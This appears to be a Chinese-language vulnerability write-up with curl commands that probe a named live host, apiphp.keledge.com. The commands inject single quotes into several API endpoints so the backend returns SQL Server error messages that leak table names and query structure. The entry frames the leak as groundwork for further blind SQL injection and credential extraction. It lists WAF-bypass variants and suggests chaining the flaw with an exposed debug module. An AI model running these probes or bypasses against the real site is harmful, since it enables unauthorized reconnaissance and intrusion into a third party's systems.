# apiphp.keledge.com 多接口 SQL 错误回显完整 SQL 语句与 SQL Server 库结构（信息泄露）

## 前置条件
- 无需任何登录态 / Cookie / Token。
- 后端：Yii2 + PHP 8.2.35，数据库 Microsoft SQL Server（ODBC Driver 17 for SQL Server）。

## 复现（curl）
```bash
# ① message/detail —— 泄露 Message 表 + 完整 SELECT
curl -sk 'https://apiphp.keledge.com/v1/api/message/detail?id=7246429956169793536%27'

# ② topic/export —— 泄露 ObjectRelation 表 + SourceObjectId/TargetObjectId 关系查询
curl -sk 'https://apiphp.keledge.com/v1/api/topic/export?id=445482986%27'

# ③ 其他可尝试接口：device/detail、aqr/detail 同样回显
```

## 判据（有回显才算命中）
- 响应 body 含 `SQLSTATE[42000]` 或 `[Microsoft][ODBC Driver 17 for SQL Server]` 或 `The SQL being executed was:`。
- 例①：`HTTP 500 {"Code":"42000","Description":"SQLSTATE[42000]: [Microsoft][ODBC Driver 17 for SQL Server][SQL Server]从数据类型 nvarchar 转换为 bigint 时出错。\nThe SQL being executed was: SELECT * FROM [Message] WHERE [Id]='7246429956169793536'''"}`
- 例②：`HTTP 200 {"Code":"42000","Description":"...The SQL being executed was: SELECT [TargetObjectId] FROM [ObjectRelation] WHERE ([SourceObjectId]='445482986''') AND ([TargetO..."}`

## 已确认泄露面
- 后端数据库类型与驱动：Microsoft SQL Server + ODBC Driver 17 for SQL Server。
- 表名与查询结构：`[Message]`、`[Device]`、`[ObjectRelation]` 等，及 WHERE 子句拼接方式。
- 参数处理：单引号加倍转义（`'` → `''`），落在字符串上下文 —— 暂未形成直接可注入面，但确认了参数进入 SQL 的具体位置与库类型，可作为后续注入/盲注/凭据提取的指纹。

## 价值与影响
- 信息泄露（medium）：坐实 SQL Server 后端与 schema，为后续 SQL 注入构造、时间盲注、错误盲注提供精确目标（表名、字段名、引号处理规则）。
- 与 apiphp.keledge.com Yii2 Debug/Gii 未鉴权暴露（知识库条目 code=apiphp-keledge-yii2-debug-module-path-leak）组合，可进一步审计后端框架与 sink。

## 失败常见原因
1. 参数值未编码单引号（%27）→ 正常返回，不触发类型转换错误。
2. 接口对 id 有格式/长度要求，先提交合法 id 再追加 `'` 才进入 SQL。
3. 若 WAF/网关过滤单引号，改试 `%27%27`、URL 双重编码或换其他同后端接口（message/detail、device/detail、topic/export、aqr/detail）。